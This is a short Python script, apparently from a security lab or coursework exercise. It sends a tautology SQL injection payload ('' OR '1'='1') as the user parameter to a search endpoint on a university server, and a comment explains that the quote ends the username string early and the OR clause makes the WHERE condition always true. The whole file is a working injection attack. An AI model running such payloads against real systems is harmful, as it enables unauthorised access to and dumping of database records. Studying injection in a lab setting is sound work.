from urllib.parse import urlencode
from urllib.request import urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5031"


def search(user):
    query = urlencode({"user": user})
    with urlopen(f"{BASE_URL}/search?{query}", timeout=10) as response:
        return response.read().decode()


if __name__ == "__main__":
    # ' closes the username string early, then OR '1'='1' makes the WHERE always true.
    print(search("' OR '1'='1"))
